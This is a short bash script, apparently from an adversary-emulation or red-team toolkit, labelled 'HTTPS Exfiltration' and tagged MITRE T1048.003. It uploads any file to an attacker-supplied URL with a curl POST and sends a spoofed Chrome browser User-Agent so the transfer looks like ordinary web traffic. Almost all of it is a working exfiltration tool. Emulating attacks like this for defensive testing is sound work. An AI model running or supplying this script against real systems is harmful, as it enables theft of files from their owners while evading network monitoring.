#!/usr/bin/env bash
# Script: HTTPS Exfiltration
# Role: Exfiltration
# MITRE: T1048.003
# Description: Secure file upload via HTTPS
# Usage: ./https-exfil.sh <file> <url>

set -euo pipefail

# Colors
GREEN='\033[0;32m'
NC='\033[0m'

log_info() { echo -e "${GREEN}[INFO]${NC} $1"; }

main() {
    if [ $# -lt 2 ]; then
        echo "Usage: $0 <file> <url>"
        exit 1
    fi
    
    local file="$1"
    local url="$2"
    
    log_info "Uploading $file to $url via HTTPS..."
    
    # Simulate a legitimate looking upload (e.g. form-data)
    curl -X POST \
         -F "data=@$file" \
         -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36" \
         "$url"
         
    log_info "Upload complete."
}

main "$@"
